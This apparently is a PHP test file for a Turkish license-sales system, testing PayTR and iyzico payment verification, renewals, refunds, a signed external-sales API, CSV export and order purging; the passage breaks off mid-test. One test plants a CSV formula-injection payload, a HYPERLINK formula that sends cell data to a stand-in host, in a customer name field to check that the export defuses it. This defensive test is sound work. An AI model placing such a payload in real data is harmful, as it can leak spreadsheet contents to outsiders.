<?php
/** Satış, ödeme sağlayıcıları ve dış satış bağlantısı testleri: php tests/sales-test.php */

require __DIR__ . '/../src/Core.php';
require __DIR__ . '/../src/Sales.php';
require __DIR__ . '/../src/Payments.php';

use Vernuko\License\{Checkout, Db, Error, ExternalSales, Http, Iyzico, Issuer, Keys, MagicLink, Orders, Paytr, PdoDb, Plan, Plugin, Products, Signer, Validate, WpDb};

$failures = 0;
$count = 0;
function check(bool $ok, string $what): void
{
    global $failures, $count;
    $count++;
    if (!$ok) {
        $failures++;
        fwrite(STDERR, "FAIL: $what\n");
    }
}

final class FakeHttp implements Http
{
    public array $calls = [];
    /** @var callable */
    public $respond;

    public function post(string $url, array $headers, string|array $body): array
    {
        $this->calls[] = [$url, $headers, $body];
        return ($this->respond)($url, $headers, $body);
    }
}

[$pem] = Signer::generate();
$now = 1794466800; // 2026-11-13T07:00:00Z
$clock = static function () use (&$now): int {
    return $now;
};
$db = new PdoDb(new PDO('sqlite::memory:'));
$db->createSchema();
$issuer = new Issuer($db, Signer::fromPem($pem, 'k1'), random_bytes(32), clock: $clock);
$orders = new Orders($db, $issuer);
$plan = new Plan('yillik', 'Vernuko Yıllık', 499000, 'new', 'Standart', 2, 365);
$renewal = new Plan('yenileme', 'Vernuko Yenileme', 399000, 'renewal', 'Standart', 2, 365);
$form = ['name' => 'Işıl Güzel', 'email' => 'isil@example.com', 'phone' => '0532 123 45 67', 'company' => 'Işıl Güzellik Ltd.', 'tax_office' => 'Kadıköy', 'tax_number' => '', 'address' => 'Moda Cd. 1', 'city' => 'İstanbul'];

// Doğrulamalar
check(Validate::tckn('10000000146') && !Validate::tckn('10000000147'), 'TCKN');
check(Validate::vkn('0000000001') && !Validate::vkn('0000000002'), 'VKN');
check(Validate::phone('0532 123 45 67') === '+905321234567' && Validate::phone('123') === null, 'telefon');
try {
    $orders->create($plan, 'paytr', ['name' => 'X'] + $form, null, '1.2.3.4');
    check(false, 'eksik ad reddedilmeli');
} catch (Error $e) {
    check($e->errorCode === 'order.invalid' && str_contains($e->getMessage(), 'Ad ve soyad'), 'eksik ad mesajı');
}

// ---------------- PayTR
$http = new FakeHttp();
$paytr = new Paytr($http, '123456', 'KEY123', 'SALT456', testMode: true);
$http->respond = fn () => [200, '{"status":"success","token":"tok-paytr"}'];
$order = $orders->create($plan, 'paytr', $form, null, '81.2.3.4');
check(preg_match('/^VK[0-9A-F]{20}$/', $order['id']) === 1, 'sipariş no harf+rakam (PayTR kuralı)');
check($paytr->iframeToken($order, $plan, 'https://site/ok', 'https://site/fail') === 'tok-paytr', 'PayTR token');
$sent = $http->calls[0][2];
$hashStr = '123456' . '81.2.3.4' . $order['id'] . 'isil@example.com' . '499000' . $sent['user_basket'] . '0' . '0' . 'TL' . '1';
check($sent['paytr_token'] === base64_encode(hash_hmac('sha256', $hashStr . 'SALT456', 'KEY123', true)), 'paytr_token belgedeki formülle');
check(json_decode(base64_decode($sent['user_basket']), true) === [['Vernuko Yıllık', '4990.00', 1]], 'sepet biçimi');
check(!isset($sent['merchant_key']) && !isset($sent['merchant_salt']), 'sırlar istekte gönderilmez');

$notify = static function (string $oid, string $status, string $total, string $key = 'KEY123', string $salt = 'SALT456') {
    return ['merchant_oid' => $oid, 'status' => $status, 'total_amount' => $total, 'payment_amount' => '499000', 'currency' => 'TL',
        'hash' => base64_encode(hash_hmac('sha256', $oid . $salt . $status . $total, $key, true))];
};
try {
    $paytr->notification(['hash' => 'x'] + $notify($order['id'], 'success', '499000'));
    check(false, 'sahte hash reddedilmeli');
} catch (Error $e) {
    check($e->errorCode === 'pay.paytr_hash', 'sahte bildirim reddedildi');
}
$n = $paytr->notification($notify($order['id'], 'success', '499000'));
$r = $orders->paid($n['orderId'], 'paytr', 'paytr', $n['totalKurus'], $n['currency'], $plan);
check($r['order']['status'] === 'paid' && count($r['licenses']) === 1 && (int) $r['licenses'][0]['max_devices'] === 2, 'PayTR ödemesi → 1 lisans');
$r2 = $orders->paid($n['orderId'], 'paytr', 'paytr', $n['totalKurus'], $n['currency'], $plan);
check(count($r2['licenses']) === 1 && count($issuer->licenses('isil@example.com')) === 1, 'tekrar gelen bildirim ikinci lisans üretmez');
check($r['granted'] === true && $r2['granted'] === false, 'e-posta yalnızca ilk onayda');

// Eksik ödeme lisans üretmez
$cheap = $orders->create($plan, 'paytr', $form, null, '81.2.3.4');
try {
    $orders->paid($cheap['id'], 'paytr', 'paytr', 100, 'TRY', $plan);
    check(false, 'eksik tutar reddedilmeli');
} catch (Error $e) {
    check($e->errorCode === 'order.amount' && $orders->find($cheap['id'])['status'] === 'mismatch' && $issuer->orderLicenses('own:' . $cheap['id']) === [], 'eksik tutar → lisans yok');
}
// Taksit faizi (fazla tutar) kabul
$inst = $orders->create($plan, 'paytr', $form, null, '81.2.3.4');
check(count($orders->paid($inst['id'], 'paytr', 'paytr', 520000, 'TRY', $plan)['licenses']) === 1, 'taksit farkıyla fazla ödeme kabul');

// ---------------- iyzico
$http = new FakeHttp();
$iyz = new Iyzico($http, 'APIKEY', 'SECRET', Iyzico::SANDBOX);
check(Iyzico::price('50.00') === '50' && Iyzico::price('10.510') === '10.51' && Iyzico::price(10.5105) === '10.5105' && Iyzico::kurusToPrice(499000) === '4990' && Iyzico::kurusToPrice(499050) === '4990.5', 'iyzico fiyat biçimi');
$order = $orders->create($plan, 'iyzico', $form + ['tax_number' => ''], null, '81.2.3.4');
$http->respond = function (string $url, array $h, $body) use ($order) {
    $token = 'tok-iyz';
    return [200, json_encode(['status' => 'success', 'token' => $token, 'conversationId' => $order['id'], 'paymentPageUrl' => 'https://sandbox-cpp.iyzipay.com?token=' . $token,
        'signature' => hash_hmac('sha256', $order['id'] . ':' . $token, 'SECRET')])];
};
$started = $iyz->initialize($order, $plan, 'https://site/geri', '11111111111');
check(str_starts_with($started['url'], 'https://sandbox-cpp.iyzipay.com') && $started['token'] === 'tok-iyz', 'iyzico ödeme sayfası adresi ve token');
$orders->setProviderToken($order['id'], $started['token']);
check($orders->find($order['id'])['provider_token'] === 'tok-iyz', 'token siparişte saklandı (müşteri dönmezse sonradan sorulur)');
[$callUrl, $headers, $body] = $http->calls[0];
check($callUrl === 'https://sandbox-api.iyzipay.com/payment/iyzipos/checkoutform/initialize/auth/ecom', 'iyzico uç noktası');
$decoded = base64_decode(substr($headers['Authorization'], strlen('IYZWSv2 ')));
preg_match('/^apiKey:APIKEY&randomKey:([^&]+)&signature:([0-9a-f]{64})$/', $decoded, $m);
check($m && $m[2] === bin2hex(hash_hmac('sha256', $m[1] . '/payment/iyzipos/checkoutform/initialize/auth/ecom' . $body, 'SECRET', true)), 'IYZWSv2 imzası belgedeki formülle');
$req = json_decode($body, true);
check($req['price'] === '4990' && $req['paidPrice'] === '4990' && $req['basketId'] === $order['id'] && $req['basketItems'][0]['itemType'] === 'VIRTUAL' && $req['buyer']['gsmNumber'] === '+905321234567', 'iyzico istek alanları');

$result = static function (string $status, string $price, string $basketId, string $secret = 'SECRET', string $fraud = '1') {
    $r = ['status' => 'success', 'paymentStatus' => $status, 'paymentId' => '9876', 'currency' => 'TRY', 'basketId' => $basketId, 'conversationId' => $basketId,
        'paidPrice' => (float) $price, 'price' => (float) $price, 'token' => 'tok-iyz', 'fraudStatus' => (int) $fraud];
    $r['signature'] = hash_hmac('sha256', implode(':', [$status, '9876', 'TRY', $basketId, $basketId, Iyzico::price($price), Iyzico::price($price), 'tok-iyz']), $secret);
    return [200, json_encode($r)];
};
$http->respond = fn () => $result('SUCCESS', '4990.00', $order['id'], 'BASKA');
try {
    $iyz->retrieve('tok-iyz');
    check(false, 'yanlış imza reddedilmeli');
} catch (Error $e) {
    check($e->errorCode === 'pay.iyzico_signature', 'iyzico sahte sonuç reddedildi');
}
$http->respond = fn () => $result('FAILURE', '4990.00', $order['id']);
check($iyz->retrieve('tok-iyz')['paid'] === false, 'başarısız ödeme');
$http->respond = fn () => $result('SUCCESS', '4990.00', $order['id'], 'SECRET', '0');
$review = $iyz->retrieve('tok-iyz');
check($review['paid'] === false && $review['review'] === true, 'fraud incelemesindeki ödeme lisans almaz ama başarısız da sayılmaz');
$http->respond = fn () => $result('SUCCESS', '4990.00', $order['id']);
$res = $iyz->retrieve('tok-iyz');
check($res['paid'] && $res['paidKurus'] === 499000 && $res['orderId'] === $order['id'], 'iyzico sonucu doğrulandı');
$paid = $orders->paid($res['orderId'], 'iyzico', $res['paymentId'], $res['paidKurus'], $res['currency'], $plan);
check(count($paid['licenses']) === 1, 'iyzico ödemesi → lisans');
try {
    $orders->paid($res['orderId'], 'paytr', 'x', 499000, 'TRY', $plan);
    check(false, 'başka sağlayıcının onayı kabul edilmemeli');
} catch (Error $e) {
    check($e->errorCode === 'order.provider', 'sağlayıcı uyuşmazlığı');
}

// ---------------- Yenileme ve iade
$key = $issuer->keyFor($paid['licenses'][0]['id']);
$before = (int) $paid['licenses'][0]['paid_until'];
$ro = $orders->create($renewal, 'paytr', $form, strtolower($key), '81.2.3.4');
$rr = $orders->paid($ro['id'], 'paytr', 'p', 399000, 'TRY', $renewal);
check(count($rr['renewed']) === 1 && (int) $rr['renewed'][0]['paid_until'] === $before + 365 * 86400, 'yenileme siparişi süre ekler');
$orders->refunded($ro['id'], 'yönetici');
check((int) $issuer->license($paid['licenses'][0]['id'])['paid_until'] === $before && $orders->find($ro['id'])['status'] === 'refunded', 'yenileme iadesi');
try {
    $orders->create($renewal, 'paytr', $form, 'VRNK-00000-00000-00000-00000', '81.2.3.4');
    check(false, 'bilinmeyen anahtarla yenileme reddedilmeli');
} catch (Error $e) {
    check(str_contains($e->getMessage(), 'Yenilenecek lisans'), 'bilinmeyen anahtar');
}
$orders->refunded($order['id'], 'yönetici');
check($issuer->license($paid['licenses'][0]['id'])['status'] === 'cancelled', 'satış iadesi lisansı bitirir');
$csv = $orders->csv($now - 86400, $now + 86400);
check(str_contains($csv, 'Işıl Güzellik Ltd.') && str_contains($csv, '4990,00') && str_contains($csv, 'İade'), 'muhasebe CSV');

// ---------------- Dış sistem satış bağlantısı
$secret = str_repeat('s', 40);
$ext = new ExternalSales($issuer, $secret);
$body = json_encode(['saleId' => 'shop-1001', 'kind' => 'new', 'customerName' => 'Dış Müşteri', 'email' => 'dis@example.com', 'edition' => 'Pro', 'devices' => 3, 'days' => 30]);
[$st] = $ext->handle('v1/sales', 't=' . $now . ',v1=' . str_repeat('0', 64), $body);
check($st === 401, 'imzasız dış satış reddedildi');
[$st] = $ext->handle('v1/sales', ExternalSales::sign($secret, $body, $now - 600), $body);
check($st === 401, 'eski imza reddedildi');
[$st, $a] = $ext->handle('v1/sales', ExternalSales::sign($secret, $body, $now), $body);
check($st === 200 && Keys::normalize($a['licenseKey']) !== null && $a['devices'] === 3, 'dış satış → lisans');
[, $b] = $ext->handle('v1/sales', ExternalSales::sign($secret, $body, $now), $body);
check($b['licenseId'] === $a['licenseId'], 'aynı saleId tekrar → aynı lisans');
$renewBody = json_encode(['saleId' => 'shop-1002', 'kind' => 'renewal', 'licenseKey' => $a['licenseKey'], 'days' => 30]);
[$st, $c] = $ext->handle('v1/sales', ExternalSales::sign($secret, $renewBody, $now), $renewBody);
check($st === 200 && $c['licenseId'] === $a['licenseId'] && $c['paidUntilUtc'] === Issuer::iso($now + 60 * 86400), 'dış yenileme');
$revoke = json_encode(['saleId' => 'shop-1001']);
[$st, $d] = $ext->handle('v1/sales/revoke', ExternalSales::sign($secret, $revoke, $now), $revoke);
check($st === 200 && $d['revoked'] === 1 && $issuer->license($a['licenseId'])['status'] === 'cancelled', 'dış iade');
[$st] = $ext->handle('v1/sales', ExternalSales::sign($secret, $body, $now), $body);
check($st === 409, 'iade edilmiş satış yeniden lisans üretmez');

// ---------------- İnceleme bulguları (1.2.0)
check(Plan::parsePrice('4.990,00') === 499000 && Plan::parsePrice('4990') === 499000 && Plan::parsePrice('4.990') === 499000 && Plan::parsePrice('49,90') === 4990, 'fiyat: Türkçe biçim');
check(Plan::parsePrice('49.90') === 4990 && Plan::parsePrice('1499.9') === 149990, 'fiyat: nokta ondalık (eskiden 100 kat oluyordu)');
check(Plan::parsePrice('1.5.0') === null && Plan::parsePrice('abc') === null && Plan::parsePrice('') === null, 'fiyat: belirsiz giriş reddedilir');

$snapOrder = $orders->create($plan, 'paytr', $form, null, '81.2.3.4');
$edited = ['yillik' => new Plan('yillik', 'Yıllık', 999900, 'new', 'Pro', 9, 30)];
$frozen = Orders::planFor($snapOrder, $edited);
check($frozen !== null && $frozen->devices === $plan->devices && $frozen->days === $plan->days && $frozen->edition === $plan->edition, 'sipariş, satın alındığı andaki paketi alır (sonradan değişen paket değil)');
check(Orders::planFor($snapOrder, []) !== null, 'paket silinse de ödenen sipariş lisansını alır');

$evil = $orders->create($plan, 'paytr', ['name' => '=HYPERLINK("https://kotu/?"&A2,"Detay") X'] + $form, null, '81.2.3.4');
$orders->paid($evil['id'], 'paytr', 'paytr:' . $evil['id'], 499000, 'TRY', $plan);
$csv = $orders->csv(0, PHP_INT_MAX, new DateTimeZone('Europe/Istanbul'));
check(str_contains($csv, "\"'=HYPERLINK") && !str_contains($csv, ';"=HYPERLINK'), 'CSV formül olarak çalışmaz');
check(str_contains($csv, '"05321234567"'), 'CSV telefon yerel biçimde (başında + yok)');
$late = $orders->create($plan, 'paytr', $form, null, '81.2.3.4');
$orders->paid($late['id'], 'paytr', 'paytr:' . $late['id'], 499000, 'TRY', $plan);
$db->execute('UPDATE {orders} SET paid_at = ? WHERE id = ?', [gmmktime(22, 30, 0, 11, 30, 2026), $late['id']]);
$december = (new DateTimeImmutable('2026-12-01 00:00:00', new DateTimeZone('Europe/Istanbul')))->getTimestamp();
$dec = $orders->csv($december, $december + 31 * 86400, new DateTimeZone('Europe/Istanbul'));
check(str_contains($dec, $late['id']) && str_contains($dec, '01.12.2026 01:30'), 'İstanbul saatiyle 1 Aralık 01:30 satışı Aralık CSV\'sinde');

$owned = $issuer->createLicense('Hesap Sahibi', 'sahip@example.com', 77, 'Standart', 1, 365, 'manual');
$issuer->createLicense('Misafir', 'misafir@example.com', null, 'Standart', 1, 365, 'manual');
$mine = $issuer->licenses(null, 77);
check(count($mine) === 1 && $mine[0]['customer_email'] === 'sahip@example.com', 'hesap yalnızca kendi lisanslarını görür (e-postayla eşleşme yok)');

// ---------------- Programlar (1.4.0)
$stokPlan = new Plan('stok-yillik', 'Stok yıllık', 299000, 'new', 'Standart', 1, 365, Products::STOK);
check(Plan::fromArray('x', ['name' => 'Eski paket', 'price_kurus' => 100])->product === Products::RANDEVU, '1.4.0 öncesi paket Randevu');
check(Plan::fromArray('x', ['product' => 'vernuko-yok'])->product === Products::RANDEVU, 'bilinmeyen program Randevu sayılır');
check(Plan::fromArray('x', $stokPlan->toArray())->product === Products::STOK, 'paketin programı kaydedilip geri okunur');
check($stokPlan->summary() === "1 bilgisayar, 1\u{00A0}yıl" && Plan::duration(180) === "6\u{00A0}ay" && Plan::duration(45) === "45\u{00A0}gün", 'süre metni');
$so = $orders->create($stokPlan, 'paytr', $form, null, '81.2.3.4');
$sp = $orders->paid($so['id'], 'paytr', 'paytr:' . $so['id'], 299000, 'TRY', Orders::planFor($so, []));
check($sp['licenses'][0]['product'] === Products::STOK, 'Stok paketi Stok lisansı üretir (sipariş anındaki paketten)');
$stokKey = $issuer->keyFor($sp['licenses'][0]['id']);
try {
    $orders->create($renewal, 'paytr', $form, $stokKey, '81.2.3.4');
    check(false, 'Randevu yenilemesi Stok anahtarıyla alınamamalı');
} catch (Error $e) {
    check(str_contains($e->getMessage(), 'Vernuko Stok içindir'), 'yanlış programın yenilemesi: açık mesaj');
}
$stokRenewal = new Plan('stok-yenileme', 'Stok yenileme', 199000, 'renewal', 'Standart', 1, 365, Products::STOK);
$sr = $orders->create($stokRenewal, 'paytr', $form, $stokKey, '81.2.3.4');
check($sr['renew_license_id'] === $sp['licenses'][0]['id'], 'Stok yenilemesi Stok anahtarıyla alınır');
$extBody = json_encode(['saleId' => 'shop-2001', 'customerName' => 'Servis', 'product' => Products::SERVIS]);
[$st, $x] = $ext->handle('v1/sales', ExternalSales::sign($secret, $extBody, $now), $extBody);
check($st === 200 && $x['product'] === Products::SERVIS && $issuer->license($x['licenseId'])['product'] === Products::SERVIS, 'dış satış programı seçer');
$extBad = json_encode(['saleId' => 'shop-2002', 'customerName' => 'X', 'product' => 'vernuko-yok']);
[$st, $x] = $ext->handle('v1/sales', ExternalSales::sign($secret, $extBad, $now), $extBad);
check($st === 400 && $x['code'] === 'license.product', 'dış satış: bilinmeyen program 400');
$extDefault = json_encode(['saleId' => 'shop-2003', 'customerName' => 'Y']);
[, $x] = $ext->handle('v1/sales', ExternalSales::sign($secret, $extDefault, $now), $extDefault);
check($x['product'] === Products::RANDEVU, 'dış satış: program yazılmazsa Randevu (eski entegrasyonlar)');

// ---------------- Lisanslarım bağlantısı
$secretKey = 'gizli-anahtar-xxxxxxxxxxxxxxxxxxxxxxxx';
$link = MagicLink::create($secretKey, 'Isil@Example.com', $now);
check(MagicLink::verify($secretKey, $link, $now + 60) === 'isil@example.com', 'giriş bağlantısı geçerli');
check(MagicLink::verify($secretKey, $link, $now + 3600) === null, 'süresi geçmiş bağlantı');
check(MagicLink::verify($secretKey, str_replace('.', '.1', $link), $now) === null && MagicLink::verify('baska', $link, $now) === null, 'değiştirilmiş bağlantı');

// ---------------- 1.5.1: denetim bulguları
// iyzico: what was actually paid (paidPrice) is compared with the order, not the basket price it echoes back (price)
$signed = static function (array $over, string $secretKey = 'SECRET') {
    $r = $over + ['status' => 'success', 'paymentStatus' => 'SUCCESS', 'paymentId' => '555', 'currency' => 'TRY', 'conversationId' => $over['basketId'], 'token' => 'tok', 'fraudStatus' => 1];
    $r['signature'] = hash_hmac('sha256', implode(':', [$r['paymentStatus'], $r['paymentId'], $r['currency'], $r['basketId'], $r['conversationId'], Iyzico::price($r['paidPrice']), Iyzico::price($r['price']), $r['token']]), $secretKey);
    return [200, json_encode($r)];
};
$http = new FakeHttp();
$iyz = new Iyzico($http, 'APIKEY', 'SECRET', Iyzico::SANDBOX);
$under = $orders->create($plan, 'iyzico', $form, null, '81.2.3.4');
$http->respond = fn () => $signed(['basketId' => $under['id'], 'price' => 4990.0, 'paidPrice' => 1.0]);
$res = $iyz->retrieve('tok');
check(($res['paidKurus'] ?? null) === 100, 'iyzico: ödenen tutar paidPrice alanından okunur (price değil)');
try {
    $orders->paid($under['id'], 'iyzico', $res['paymentId'], $res['paidKurus'] ?? $res['priceKurus'], $res['currency'], $plan);
    check(false, 'iyzico: 1 TL ödenmiş 4.990 TL\'lik sipariş lisans almamalı');
} catch (Error $e) {
    check($e->errorCode === 'order.amount' && $issuer->orderLicenses('own:' . $under['id']) === [], 'iyzico: eksik ödenen sipariş lisans almaz');
}
$http->respond = fn () => $signed(['basketId' => $under['id'], 'price' => 4990.0, 'paidPrice' => 5239.5]);
check(($iyz->retrieve('tok')['paidKurus'] ?? null) === 523950, 'iyzico: taksit farkıyla ödenen tutar');

// Placeholder or empty provider settings are "not set up" (a sample wp-config line must not open the notification endpoint)
$real = ['123456', 'Tk9aQ2xLm4Rs8YbN', 'Hq3ZpW7uJd5GcV2e'];
check(Paytr::fromSettings($http, ...$real) instanceof Paytr && Paytr::fromSettings($http, 123456, $real[1], $real[2]) instanceof Paytr, 'PayTR: gerçek değerlerle kurulu');
$placeholders = ['...', '', '   ', 'xxxxxxxxxxxxxxxx', '****************', 'your-merchant-key', 'CHANGE_ME', '<merchant key>', 'BURAYA-YAZIN', 'placeholder', '0000000000000000', 'kisa', null, false, true, []];
$accepted = [];
foreach ($placeholders as $bad) {
    foreach ([[$real[0], $bad, $real[2]], [$real[0], $real[1], $bad]] as $args) {
        if (Paytr::fromSettings($http, ...$args) !== null) {
            $accepted[] = var_export($bad, true);
        }
    }
}
check($accepted === [], 'PayTR: boş ya da örnek anahtar/salt kurulu sayılmaz' . ($accepted ? ' (kabul edilen: ' . implode(', ', array_unique($accepted)) . ')' : ''));
check(Paytr::fromSettings($http, '', $real[1], $real[2]) === null && Paytr::fromSettings($http, '...', $real[1], $real[2]) === null && Paytr::fromSettings($http, 'your-merchant-id', $real[1], $real[2]) === null, 'PayTR: boş ya da örnek mağaza numarası kurulu sayılmaz');
check(Iyzico::fromSettings($http, 'sandbox-Qm4Rs8YbNTk9aQ2xL', 'sandbox-Jd5GcV2eHq3ZpW7u') instanceof Iyzico && Iyzico::fromSettings($http, '...', 'sandbox-Jd5GcV2eHq3ZpW7u') === null
    && Iyzico::fromSettings($http, 'sandbox-Qm4Rs8YbNTk9aQ2xL', '...') === null && Iyzico::fromSettings($http, 'your-api-key', 'your-secret-key') === null, 'iyzico: boş ya da örnek anahtar kurulu sayılmaz');
$forged = ['merchant_oid' => 'VK00000000000000000000', 'status' => 'success', 'total_amount' => '499000', 'hash' => base64_encode(hash_hmac('sha256', 'VK00000000000000000000' . '...' . 'success' . '499000', '...', true))];
check(Paytr::fromSettings($http, '123456', '...', '...') === null, 'PayTR: "..." ile yazılmış örnek ayar bildirim kabul etmez (uç nokta "kurulu değil" der)');

// A cancelled (refunded) license is not brought back by buying a renewal; nobody pays for a renewal that will be refused
$gone = $issuer->createLicense('İade Edilmiş', 'iade@example.com', null, 'Standart', 2, 365, 'manual');
$issuer->cancel($gone['id'], true, 'test: iade');
try {
    $orders->create($renewal, 'paytr', $form, $gone['key'], '81.2.3.4');
    check(false, 'iptal edilmiş lisansa yenileme siparişi açılmamalı');
} catch (Error $e) {
    check($e->errorCode === 'order.invalid' && str_contains($e->getMessage(), 'yenilenemez'), 'iptal/iade edilmiş lisansa yenileme siparişi açılmaz (ödeme alınmadan)');
}
$goneBody = json_encode(['saleId' => 'shop-3001', 'kind' => 'renewal', 'licenseKey' => $gone['key'], 'days' => 365]);
[$st, $x] = $ext->handle('v1/sales', ExternalSales::sign($secret, $goneBody, $now), $goneBody);
check($st === 409 && ($x['code'] ?? '') === 'grant.cancelled' && array_keys($x) === ['code', 'message'] && $issuer->license($gone['id'])['status'] === 'cancelled', 'dış yenileme iptal edilmiş lisansı diriltmez (409 grant.cancelled)');

// A failing database on the sales endpoint: the usual error reply, no PHP fatal, nothing internal in it
$brokenDb = new class implements Db {
    public function rows(string $sql, array $params = []): array
    {
        throw new RuntimeException('Veritabanı hatası: Table wp_vernuko_grants is marked as crashed');
    }

    public function execute(string $sql, array $params = []): int
    {
        throw new RuntimeException('Veritabanı hatası: Table wp_vernuko_grants is marked as crashed');
    }

    public function transaction(callable $work): mixed
    {
        return $work();
    }
};
$log = tempnam(sys_get_temp_dir(), 'vk-log');
ini_set('error_log', $log);
$brokenBody = json_encode(['saleId' => 'shop-3002', 'customerName' => 'X']);
try {
    [$st, $x] = (new ExternalSales(new Issuer($brokenDb, Signer::fromPem($pem, 'k1'), random_bytes(32), clock: $clock), $secret))->handle('v1/sales', ExternalSales::sign($secret, $brokenBody, $now), $brokenBody);
    check($st === 500 && $x['code'] === 'server.error' && array_keys($x) === ['code', 'message'] && !str_contains($x['message'], 'crashed'), 'dış satış: veritabanı hatası 500 server.error, iç ayrıntı sızmaz');
} catch (Throwable $t) {
    check(false, 'dış satış: veritabanı hatası uç noktadan dışarı taştı: ' . get_class($t));
}
ini_restore('error_log');
unlink($log);

// ---------------- 1.5.1: bekleyen siparişler — ödeme başlatıldıysa 3 günde silinmez
$purgeDb = new PdoDb(new PDO('sqlite::memory:'));
$purgeDb->createSchema();
$pIssuer = new Issuer($purgeDb, Signer::fromPem($pem, 'k1'), random_bytes(32), clock: $clock);
$pOrders = new Orders($purgeDb, $pIssuer);
$status = static fn (string $id): ?string => $purgeDb->rows('SELECT status FROM {orders} WHERE id = ?', [$id])[0]['status'] ?? null;
$planOf = static fn (array $o): Plan => Orders::planFor($o, []);
$start = $now;
$neverStarted = $pOrders->create($plan, 'iyzico', $form, null, '81.2.3.4');
$failedOrder = $pOrders->create($plan, 'paytr', $form, null, '81.2.3.4');
$pOrders->failed($failedOrder['id'], 'kart reddedildi');
$paidIyz = $pOrders->create($plan, 'iyzico', $form, null, '81.2.3.4');   // paid at iyzico; the customer closed the tab
$pOrders->setProviderToken($paidIyz['id'], 'tok-paid');
$openIyz = $pOrders->create($plan, 'iyzico', $form, null, '81.2.3.4');   // iyzico never gives a result
$pOrders->setProviderToken($openIyz['id'], 'tok-open');
$paytrOrder = $pOrders->create($plan, 'paytr', $form, null, '81.2.3.4'); // PayTR's notification has not arrived (yet)
$pOrders->setProviderToken($paytrOrder['id'], 'tok-paytr');
$done = $pOrders->create($plan, 'paytr', $form, null, '81.2.3.4');
$pOrders->paid($done['id'], 'paytr', 'paytr:' . $done['id'], 499000, 'TRY', $plan);

$now = $start + 4 * 86400;
$pOrders->purgeStale();
check($status($neverStarted['id']) === null && $status($failedOrder['id']) === null, 'ödemesi hiç başlamamış ve başarısız siparişler 3 günde silinir (eskisi gibi)');
check($status($paidIyz['id']) === 'pending' && $status($openIyz['id']) === 'pending' && $status($paytrOrder['id']) === 'pending' && $status($done['id']) === 'paid', 'ödemesi başlatılmış bekleyen sipariş 3 günde silinmez');

// The daily run asks iyzico about its pending orders (PayTR cannot be asked: it reports by itself)
$iyzHttp = new FakeHttp();
$pIyz = new Iyzico($iyzHttp, 'APIKEY', 'SECRET', Iyzico::SANDBOX);
$iyzHttp->respond = function (string $url, array $h, $body) use ($signed, $paidIyz) {
    $token = json_decode($body, true)['token'];
    return $token === 'tok-paid' ? $signed(['basketId' => $paidIyz['id'], 'price' => 4990.0, 'paidPrice' => 4990.0, 'token' => 'tok-paid']) : [200, '{"status":"failure","errorCode":"5000","errorMessage":"tamamlanmamış"}'];
};
$mailed = [];
$asked = [];
$ask = function (array $o) use ($pOrders, $pIyz, $planOf, &$mailed, &$asked): void {
    $asked[] = $o['id'];
    $pOrders->settleIyzico($pIyz, $o['id'], (string) $o['provider_token'], $planOf, function (array $r) use (&$mailed): void {
        $mailed[] = $r['order']['id'];
    }, true);
};
$pOrders->purgeStale($ask);
sort($asked);
$expectAsked = [$paidIyz['id'], $openIyz['id']];
sort($expectAsked);
check($asked === $expectAsked, 'günlük denetim yalnızca ödemesi başlatılmış bekleyen iyzico siparişlerini sorar');
check($status($paidIyz['id']) === 'paid' && count($pIssuer->orderLicenses('own:' . $paidIyz['id'])) === 1 && $mailed === [$paidIyz['id']], 'iyzico\'da ödenmiş ama müşterisi dönmemiş sipariş: lisans verilir, e-posta gönderilir');
check($status($openIyz['id']) === 'pending' && (int) $pOrders->find($openIyz['id'])['checked_at'] === $now, 'iyzico sonuç vermediyse sipariş bekler; ne zaman sorulduğu yazılır');
$asked = [];
$now += 3600;
$pOrders->purgeStale($ask);
check($asked === [], 'aynı sipariş bir saat sonra yeniden sorulmaz');
$now += 2 * 86400; // day 6: older than 3 days → once a week
$pOrders->purgeStale($ask);
check($asked === [], 'üç günden eski sipariş haftada bir sorulur (iki gün sonra sorulmaz)');
$now += 6 * 86400; // day 12
$pOrders->purgeStale($ask);
check($asked === [$openIyz['id']], 'üç günden eski sipariş bir hafta sonra yeniden sorulur');
// Day 31: given up — asked one last time, then deleted with a line for the admin (order number only)
$now = $start + 31 * 86400;
$asked = [];
$pOrders->purgeStale($ask);
$purged = array_column($pIssuer->auditLines([Orders::PURGED], $start), 'detail');
check($asked === [$openIyz['id']] && $status($openIyz['id']) === null && $status($paytrOrder['id']) === null && $status($paidIyz['id']) === 'paid' && $status($done['id']) === 'paid', '30 günde sonuçlanmayan başlatılmış sipariş son kez sorulup silinir; ödenmişler hiç silinmez');
check(count($purged) === 2 && str_contains(implode(' ', $purged), $openIyz['id']) && str_contains(implode(' ', $purged), $paytrOrder['id']) && !str_contains(implode(' ', $purged), 'isil@example.com') && !str_contains(implode(' ', $purged), 'Işıl'), 'silinen başlatılmış sipariş yönetici kaydına sipariş numarasıyla yazılır (kişisel veri yok)');

// iyzico answers
$now = $start;
$sOrder = $pOrders->create($plan, 'iyzico', $form, null, '81.2.3.4');
$iyzHttp->respond = fn () => [0, ''];
check($pOrders->settleIyzico($pIyz, $sOrder['id'], 'tok', $planOf) === 'unknown' && $status($sOrder['id']) === 'pending', 'iyzico\'ya ulaşılamadı: sipariş olduğu gibi kalır');
$iyzHttp->respond = fn () => $signed(['basketId' => $sOrder['id'], 'price' => 4990.0, 'paidPrice' => 4990.0, 'fraudStatus' => 0]);
check($pOrders->settleIyzico($pIyz, $sOrder['id'], 'tok', $planOf) === 'review' && $status($sOrder['id']) === 'pending', 'iyzico incelemesi sürüyor: sipariş bekler');
$iyzHttp->respond = fn () => $signed(['basketId' => 'VKBASKASIPARIS0000000', 'price' => 4990.0, 'paidPrice' => 4990.0]);
check($pOrders->settleIyzico($pIyz, $sOrder['id'], 'tok', $planOf) === 'unknown' && $status($sOrder['id']) === 'pending', 'başka siparişin ödemesi bu siparişi ödenmiş yapmaz');
$iyzHttp->respond = fn () => $signed(['basketId' => $sOrder['id'], 'price' => 4990.0, 'paidPrice' => 4990.0, 'paymentStatus' => 'FAILURE']);
check($pOrders->settleIyzico($pIyz, $sOrder['id'], 'tok', $planOf) === 'failed' && $status($sOrder['id']) === 'failed', 'iyzico başarısız dedi: sipariş başarısız');

// PayTR says "paid" for an order this site cannot find (deleted, never existed): not "handled" — the admin is told
$pPaytr = new Paytr(new FakeHttp(), '123456', 'KEY123', 'SALT456');
$known = $pOrders->create($plan, 'paytr', $form, null, '81.2.3.4');
check($pOrders->settlePaytr($pPaytr->notification($notify($known['id'], 'success', '499000')), $planOf) === 'paid' && $status($known['id']) === 'paid', 'PayTR bildirimi: bilinen sipariş ödenir');
$before = count($pIssuer->auditLines([Orders::UNMATCHED], $start));
